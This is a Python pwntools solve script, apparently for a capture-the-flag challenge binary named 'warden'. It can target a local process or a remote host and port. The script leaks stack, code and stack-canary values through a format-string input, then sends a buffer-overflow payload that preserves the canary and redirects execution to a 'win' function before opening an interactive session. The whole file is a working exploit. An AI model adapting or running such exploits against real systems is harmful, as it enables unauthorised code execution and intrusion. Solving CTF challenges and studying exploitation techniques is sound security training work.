from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./warden"
context.binary = exe = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    sla(b'breached.\n', b'%18$p|%3$p|%15$p|')
    stack = int(chall.recvuntil(b'|')[:-1], 16) + 0x100
    win = int(chall.recvuntil(b'|')[:-1], 16) - 0xab
    got = win + 0x2c28
    canary = int(chall.recvuntil(b'|')[:-1], 16)
    log.info(f"stack: {hex(stack)}")
    log.info(f"win: {hex(win)}")
    log.info(f"got: {hex(got)}")
    log.info(f"canary: {hex(canary)}")
    payload = b'\x00' * 0x20
    payload += p(canary, 32)
    payload += b'A' * 0x4
    payload += p(got, 32)
    payload += p(stack, 32)
    payload += p(win, 32)
    sla(b'Pow Pow', payload)
    check()

if __name__ == "__main__":
    main()
